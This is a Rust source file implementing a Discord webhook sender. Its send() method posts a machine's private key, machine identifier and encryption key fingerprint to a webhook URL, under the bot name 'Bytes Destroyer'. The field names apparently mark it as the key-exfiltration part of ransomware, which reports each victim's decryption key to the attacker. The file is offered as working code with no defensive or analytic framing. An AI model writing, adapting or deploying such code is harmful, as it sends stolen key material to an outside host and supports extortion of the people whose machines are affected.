pub use reqwest::blocking::Client;
pub use serde_json::json;

pub struct DiscordWebhook {
    pub url: String,
    pub private_key: String,
    pub machine_identifier: String,
    pub encryption_key_fingerprint: String,
}

impl DiscordWebhook {
    pub fn new(
        private_key: String,
        machine_identifier: String,
        encryption_key_fingerprint: String,
    ) -> Result<DiscordWebhook, String> {
        let url = std::env::var("DISCORD_WEBHOOK").map_err(|_| "DISCORD_WEBHOOK not set in .env".to_string())?;

        Ok(DiscordWebhook {
            url,
            private_key,
            machine_identifier,
            encryption_key_fingerprint,
        })
    }

    pub fn send(&self) -> Result<(), String> {
        let client = Client::new();

        let payload = json!({
            "username": "Bytes Destroyer",
            "embeds": [{
                "title": "Machine Information",
                "color": 0x3D2022,
                "fields": [
                    {
                        "name": "Private Key",
                        "value": self.private_key,
                        "inline": false
                    },
                    {
                        "name": "Machine Identifier",
                        "value": self.machine_identifier,
                        "inline": false
                    },
                    {
                        "name": "Encryption Key Fingerprint",
                        "value": self.encryption_key_fingerprint,
                        "inline": false
                    }
                ]
            }]
        });

        let response = client
            .post(&self.url)
            .json(&payload)
            .send()
            .map_err(|e| format!("Webhook request failed: {e}"))?;

        if !response.status().is_success() {
            return Err(format!(
                "Discord returned HTTP status: {}",
                response.status()
            ));
        }

        Ok(())
    }
}